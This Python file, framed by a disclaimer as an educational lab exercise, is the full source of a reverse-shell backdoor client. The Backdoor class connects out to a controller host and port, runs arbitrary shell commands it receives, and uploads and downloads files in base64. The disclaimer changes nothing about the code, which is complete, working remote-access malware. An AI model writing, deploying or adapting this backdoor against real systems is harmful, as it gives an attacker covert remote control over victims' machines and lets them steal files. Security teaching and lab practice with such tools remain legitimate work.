"""
⚠️  FOR EDUCATIONAL USE ONLY — ISOLATED VM ENVIRONMENT
This is a lab exercise for academic purposes. Do NOT run on real systems
you do not own. Do NOT use against public IPs.
"""

import base64
import json
import os
import socket
import subprocess


class Backdoor:
    def __init__(self, ip: str, port: int):
        self.connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.connection.connect((ip, port))

    # ---------- framing ----------
    def _recv_exact(self, n: int) -> bytes:
        buf = b""
        while len(buf) < n:
            chunk = self.connection.recv(n - len(buf))
            if not chunk:
                return b""
            buf += chunk
        return buf

    def safe_send(self, data):
        encoded = json.dumps(data).encode("utf-8")
        self.connection.sendall(len(encoded).to_bytes(4, "big") + encoded)

    def safe_receive(self):
        raw_len = self._recv_exact(4)
        if not raw_len:
            return ""
        msg_len = int.from_bytes(raw_len, "big")
        return json.loads(self._recv_exact(msg_len).decode("utf-8"))

    # ---------- handlers ----------
    def change_path(self, path: str) -> str:
        try:
            os.chdir(path)
            return f"[+] cwd = {os.getcwd()}"
        except Exception as e:
            return f"[error] {e}"

    def write_file(self, path: str, content_b64: str) -> str:
        try:
            with open(path, "wb") as f:
                f.write(base64.b64decode(content_b64))
            return f"[+] Written: {path}"
        except Exception as e:
            return f"[error] {e}"

    def read_file(self, path: str) -> str:
        try:
            with open(path, "rb") as f:
                return base64.b64encode(f.read()).decode("utf-8")
        except Exception as e:
            return f"[error] {e}"

    def execute_commands(self, command: list) -> str:
        cmd = command[0]

        if cmd == "cd" and len(command) > 1:
            return self.change_path(command[1])

        if cmd == "download" and len(command) > 1:
            return self.read_file(command[1])

        if cmd == "upload" and len(command) > 2:
            return self.write_file(command[1], command[2])

        try:
            out = subprocess.check_output(
                " ".join(command), shell=True, stderr=subprocess.STDOUT
            )
            return out.decode("utf-8", errors="replace")
        except subprocess.CalledProcessError as e:
            return e.output.decode("utf-8", errors="replace")
        except Exception as e:
            return f"[error] {e}"

    # ---------- loop ----------
    def run(self):
        while True:
            command = self.safe_receive()
            if not command:
                break
            if isinstance(command, list) and command[0] == "exit":
                self.safe_send("[+] bye")
                break
            self.safe_send(self.execute_commands(command))


if __name__ == "__main__":
    HOST = os.environ.get("LAB_HOST", "127.0.0.1")
    PORT = int(os.environ.get("LAB_PORT", "4444"))
    print(f"[edu-client] connecting to {HOST}:{PORT} (isolated lab only)")
    Backdoor(HOST, PORT).run()